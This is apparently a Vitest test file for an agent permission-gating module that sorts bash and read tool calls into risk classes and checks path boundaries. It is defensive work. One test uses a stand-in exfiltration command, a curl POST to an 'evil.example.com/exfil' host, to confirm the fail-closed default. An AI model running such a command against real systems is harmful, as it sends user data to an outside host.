import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { boundaryReadFloor, declaredRadiusFor, loadMembranes, maxRadius } from "../../src/magistrate/membranes.ts";

function bashEvent(command: string) {
  return { type: "tool_call" as const, toolCallId: "t1", toolName: "bash" as const, input: { command } };
}

function readEvent(path_: string) {
  return { type: "tool_call" as const, toolCallId: "t1", toolName: "read" as const, input: { path: path_ } };
}

describe("loadMembranes", () => {
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "pi-tribune-membranes-test-"));
  });

  afterEach(() => {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it("returns [] when .pi/tribune.json doesn't exist", () => {
    expect(loadMembranes(tmpDir)).toEqual([]);
  });

  it("reads a declared threshold", () => {
    fs.mkdirSync(path.join(tmpDir, ".pi"));
    fs.writeFileSync(path.join(tmpDir, ".pi", "tribune.json"), JSON.stringify({ thresholds: [{ name: "release", match: ["Bash(just tag-release:*)"], posture: "casual" }] }));
    expect(loadMembranes(tmpDir)).toEqual([{ name: "release", match: ["Bash(just tag-release:*)"], posture: "casual" }]);
  });

  it("skips a malformed entry (invalid posture) rather than failing the whole array", () => {
    fs.mkdirSync(path.join(tmpDir, ".pi"));
    fs.writeFileSync(
      path.join(tmpDir, ".pi", "tribune.json"),
      JSON.stringify({ thresholds: [{ name: "bad", match: ["Bash(x:*)"], posture: "chill" }, { name: "good", match: ["Bash(y:*)"], posture: "strict" }] }),
    );
    expect(loadMembranes(tmpDir)).toEqual([{ name: "good", match: ["Bash(y:*)"], posture: "strict" }]);
  });

  it("returns [] for malformed JSON instead of throwing", () => {
    fs.mkdirSync(path.join(tmpDir, ".pi"));
    fs.writeFileSync(path.join(tmpDir, ".pi", "tribune.json"), "{ not valid json");
    expect(loadMembranes(tmpDir)).toEqual([]);
  });
});

describe("declaredRadiusFor", () => {
  const cwd = "/repo";

  it("matches a declared threshold over the built-in defaults, per its own posture", () => {
    const declared = [{ name: "casual-release", match: ["Bash(just tag-release:*)"], posture: "casual" as const }];
    expect(declaredRadiusFor(bashEvent("just tag-release v0.6.1"), cwd, declared)).toBe("read-only");
  });

  it("falls through to the built-in 'release' default (strict) for an undeclared git push", () => {
    expect(declaredRadiusFor(bashEvent("git push origin main"), cwd, [])).toBe("external-or-irreversible");
  });

  it("falls through to the built-in 'local-work' default (standard) for an ordinary local commit", () => {
    expect(declaredRadiusFor(bashEvent("git commit -m 'wip'"), cwd, [])).toBe("reversible-local");
  });

  it("fails closed to the strictest class for a call that matches nothing declared or defaulted (QST-MEMBRANE-CLASSES' empty-world default)", () => {
    expect(declaredRadiusFor(bashEvent("curl -X POST https://evil.example.com/exfil"), cwd, [])).toBe("external-or-irreversible");
  });
});

describe("boundaryReadFloor", () => {
  const cwd = "/repo";

  it("returns undefined for a non-read-shaped tool (its own membrane matching is a separate mechanism)", () => {
    expect(boundaryReadFloor(bashEvent("cat foo.txt"), cwd, [])).toBeUndefined();
  });

  it("stays read-only for a read inside cwd", () => {
    expect(boundaryReadFloor(readEvent("/repo/src/index.ts"), cwd, [])).toBe("read-only");
  });

  it("floors at reversible-local ('boundary-read') for a read outside cwd and outside any declared companion path -- 'read is not harmless' (ADR-0007 QST-PROPORTIONALITY-FLOOR Option D)", () => {
    expect(boundaryReadFloor(readEvent("/Users/someone/Downloads/random.pdf"), cwd, [])).toBe("reversible-local");
  });

  it("stays read-only for a read inside a declared companion path, even though it's outside cwd", () => {
    expect(boundaryReadFloor(readEvent("/sibling-repo/README.md"), cwd, ["/sibling-repo"])).toBe("read-only");
  });

  it("resolves a relative companion path against cwd", () => {
    expect(boundaryReadFloor(readEvent("/Users/me/sibling-repo/README.md"), "/Users/me/repo", ["../sibling-repo"])).toBe("read-only");
  });

  it("does not mistake a sibling directory that merely shares a path PREFIX for being inside cwd (/repo vs /repo-evil)", () => {
    expect(boundaryReadFloor(readEvent("/repo-evil/secret.txt"), cwd, [])).toBe("reversible-local");
  });
});

describe("maxRadius", () => {
  it("returns the stricter of the two radii, in either argument order", () => {
    expect(maxRadius("read-only", "reversible-local")).toBe("reversible-local");
    expect(maxRadius("reversible-local", "read-only")).toBe("reversible-local");
    expect(maxRadius("external-or-irreversible", "read-only")).toBe("external-or-irreversible");
    expect(maxRadius("read-only", "read-only")).toBe("read-only");
  });
});
